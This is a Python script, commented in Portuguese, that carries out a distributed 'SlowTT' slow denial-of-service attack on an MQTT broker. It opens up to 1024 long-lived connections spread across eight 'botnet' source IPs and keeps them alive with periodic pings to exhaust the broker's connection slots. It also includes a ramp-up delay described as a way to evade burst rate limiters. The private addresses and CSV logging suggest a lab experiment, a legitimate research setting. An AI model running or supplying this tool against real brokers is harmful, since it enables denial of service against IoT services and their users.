#!/usr/bin/env python3
import argparse
import csv
import os
import socket
import ssl
import sys
import threading
import time

BROKER_HOST = "10.0.2.10"
BROKER_PORT = 1883
NUM_CONNECTIONS = 1024  # Ajustado para 1024 como padrão (128 soquetes x 8 IPs)
KEEP_ALIVE = 65535
WAIT_TIMEOUT = 45

TENTATIVAS_CSV = "/scripts/ataque_tentativas.csv"

# O pool de 8 IPs da Botnet que passam pelo Gateway NAT
SRC_IPS = [
    "10.0.1.20", "10.0.1.21", "10.0.1.22", "10.0.1.23",
    "10.0.1.24", "10.0.1.25", "10.0.1.26", "10.0.1.27"
]

active_connections = []
lock = threading.Lock()
csv_lock = threading.Lock()
running = True

def init_tentativas_csv():
    os.makedirs(os.path.dirname(TENTATIVAS_CSV), exist_ok=True)
    with open(TENTATIVAS_CSV, mode="w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["thread_id", "src_ip", "client_id", "ts_tentativa", "resultado", "ts_resultado"])

def log_tentativa(thread_id, src_ip, client_id, ts_tentativa, resultado, ts_resultado):
    with csv_lock:
        with open(TENTATIVAS_CSV, mode="a", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow([thread_id, src_ip, client_id, f"{ts_tentativa:.6f}", resultado, f"{ts_resultado:.6f}"])

def build_mqtt_connect_packet(client_id, keep_alive):
    protocol_name = b"MQTT"
    protocol_level = 4
    connect_flags = 0x02
    client_id_bytes = client_id.encode("utf-8")
    payload = len(client_id_bytes).to_bytes(2, "big") + client_id_bytes
    variable_header = (len(protocol_name).to_bytes(2, "big") + protocol_name +
                       protocol_level.to_bytes(1, "big") + connect_flags.to_bytes(1, "big") +
                       keep_alive.to_bytes(2, "big"))
    variable_and_payload = variable_header + payload
    return b"\x10" + len(variable_and_payload).to_bytes(1, "big") + variable_and_payload

def build_mqtt_pingreq_packet():
    return b"\xc0\x00"

def attack_worker(thread_id, host, port, keep_alive, wt, use_tls, src_ip):
    global running
    client_id = f"bot_{thread_id}_{int(time.time())}"
    ts_tentativa = time.time()
    sock = None

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        if src_ip:
            sock.bind((src_ip, 0)) # Associa o soquete ao IP específico da botnet
        sock.settimeout(8.0)

        if use_tls:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)

        sock.connect((host, port))
        sock.sendall(build_mqtt_connect_packet(client_id, keep_alive))

        connack = sock.recv(4)
        if len(connack) < 4 or connack[0] != 0x20 or connack[3] != 0x00:
            log_tentativa(thread_id, src_ip, client_id, ts_tentativa, "RECUSADA", time.time())
            sock.close()
            return

        log_tentativa(thread_id, src_ip, client_id, ts_tentativa, "OK", time.time())

        with lock:
            active_connections.append(sock)

        sock.settimeout(None)
        ping_packet = build_mqtt_pingreq_packet()

        while running:
            time.sleep(wt)
            try:
                sock.sendall(ping_packet)
                sock.settimeout(4.0)
                sock.recv(2)
                sock.settimeout(None)
            except Exception:
                break

    except socket.timeout:
        log_tentativa(thread_id, src_ip, client_id, ts_tentativa, "TIMEOUT", time.time())
    except Exception:
        log_tentativa(thread_id, src_ip, client_id, ts_tentativa, "ERRO", time.time())
    finally:
        if sock:
            try: sock.close()
            except: pass

def main():
    global running
    parser = argparse.ArgumentParser(description="Ataque SlowTT Distribuído (Multi-IP)")
    parser.add_argument("--host", default=BROKER_HOST)
    parser.add_argument("--port", type=int, default=BROKER_PORT)
    parser.add_argument("-c", "--connections", type=int, default=NUM_CONNECTIONS)
    parser.add_argument("-k", "--keepalive", type=int, default=KEEP_ALIVE)
    parser.add_argument("-wt", "--waittimeout", type=int, default=WAIT_TIMEOUT)
    parser.add_argument("--tls", action="store_true")
    args = parser.parse_args()

    init_tentativas_csv()

    print("=" * 60)
    print("      INICIANDO ATAQUE SLOWTT DISTRIBUÍDO (8 IPs)      ")
    print("=" * 60)
    print(f" Alvo           : {args.host}:{args.port}")
    print(f" Total Conexões : {args.connections} diluídas na botnet")
    print("=" * 60)

    threads = []
    for i in range(args.connections):
        if not running: break
        
        # Round-robin: Distribui a carga sequencialmente pelos 8 IPs
        src_ip = SRC_IPS[i % len(SRC_IPS)] 
        
        t = threading.Thread(target=attack_worker, args=(i, args.host, args.port, args.keepalive, args.waittimeout, args.tls, src_ip))
        t.daemon = True
        threads.append(t)
        t.start()
        
        # Ramp-up: Atrasa a abertura para simular tráfego furtivo e burlar limitadores de burst (L4)
        time.sleep(0.05) 

    try:
        while True:
            time.sleep(1)
            with lock:
                print(f"\r[STATUS] Conexões ativas no Broker: {len(active_connections)}/{args.connections}", end="", flush=True)
    except KeyboardInterrupt:
        running = False
        sys.exit(0)

if __name__ == "__main__":
    main()
